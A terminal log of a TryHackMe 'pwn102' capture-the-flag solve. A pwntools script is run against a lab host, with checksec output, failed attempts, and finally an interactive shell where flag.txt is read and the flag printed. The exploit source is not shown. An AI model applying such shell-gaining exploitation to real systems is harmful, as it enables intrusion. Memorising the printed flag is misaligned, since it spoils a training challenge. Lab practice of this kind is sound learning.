┌──(global)─(ajp㉿kali)-[~/codeplay/htb/tryhackme/pwn102]
└─$ python3 solution.py                                                                                 [10.10.14.214]
[*] '/home/ajp/codeplay/htb/tryhackme/pwn102/pwn102.pwn102'
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        PIE enabled
    Stripped:   No
[+] Starting local process '/usr/bin/qemu-x86_64': pid 1965159
[*] Switching to interactive mode

I need badf00d to fee1dead
Am I right? $ ls
I'm feeling dead, coz you said I need bad food :(
[*] Got EOF while reading in interactive
$ ls
[*] Process '/usr/bin/qemu-x86_64' stopped with exit code 57 (pid 1965159)
[*] Got EOF while sending in interactive


This is interactive pwn102

```
lobal)─(ajp㉿kali)-[~/codeplay/htb/tryhackme/pwn102]
└─$ python3 solution.py REMOTE HOST=10.48.189.12 PORT=9002
[*] '/home/ajp/codeplay/htb/tryhackme/pwn102/pwn102.pwn102'
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        PIE enabled
    Stripped:   No
[.] Opening connection to 10.48.189.12 on port 9002: Trying 10.48.1[+] Opening connection to 10.48.189.12 on port 9002: Done
[*] Switching to interactive mode
I'm feeling dead, coz you said I need bad food :(
[*] Got EOF while reading in interactive
$ ls
$ exit
[*] Closed connection to 10.48.189.12 port 9002
[*] Got EOF while sending in interactive
                                                                   
┌──(global)─(ajp㉿kali)-[~/codeplay/htb/tryhackme/pwn102]
└─$ python3 solution.py REMOTE HOST=10.48.189.12 PORT=9002
[*] '/home/ajp/codeplay/htb/tryhackme/pwn102/pwn102.pwn102'
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        PIE enabled
    Stripped:   No
[◐] Opening connection to 10.48.189.12 on port 9002: Trying 10.48.1[+] Opening connection to 10.48.189.12 on port 9002: Done
[*] Switching to interactive mode
I need badf00d to fee1dead
Am I right? Yes, I need c0ff33 to c0d3
$ ls
flag.txt
pwn102
pwn102.c
$ cat flag.txt
THM{y3s_1_n33D_C0ff33_to_C0d3_<3}
$  
```